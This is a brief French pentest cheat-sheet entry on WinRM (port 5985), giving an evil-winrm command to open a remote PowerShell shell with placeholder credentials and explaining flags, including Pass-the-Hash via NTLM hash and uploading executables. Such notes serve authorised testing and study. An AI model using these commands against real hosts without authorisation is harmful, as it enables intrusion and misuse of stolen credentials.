# 5985 - WinRM

WinRM (Windows Remote Management) expose un shell PowerShell distant. L'utilisateur doit etre membre de `Remote Management Users` ou admin local.

## Exploitation

### Shell interactif avec evil-winrm
```bash
evil-winrm -u '$USER' -p '$PASS' -i $IP
```
Ouvre un shell PowerShell sur la cible.
- `-u` : nom d'utilisateur
- `-p` : password en clair
- `-H` : hash NTLM (pour Pass-the-Hash, a la place de `-p`)
- `-i` : adresse IP de la cible
- `-s` : chemin local vers des scripts PowerShell a charger automatiquement
- `-e` : chemin local vers des executables a rendre disponibles via `upload`
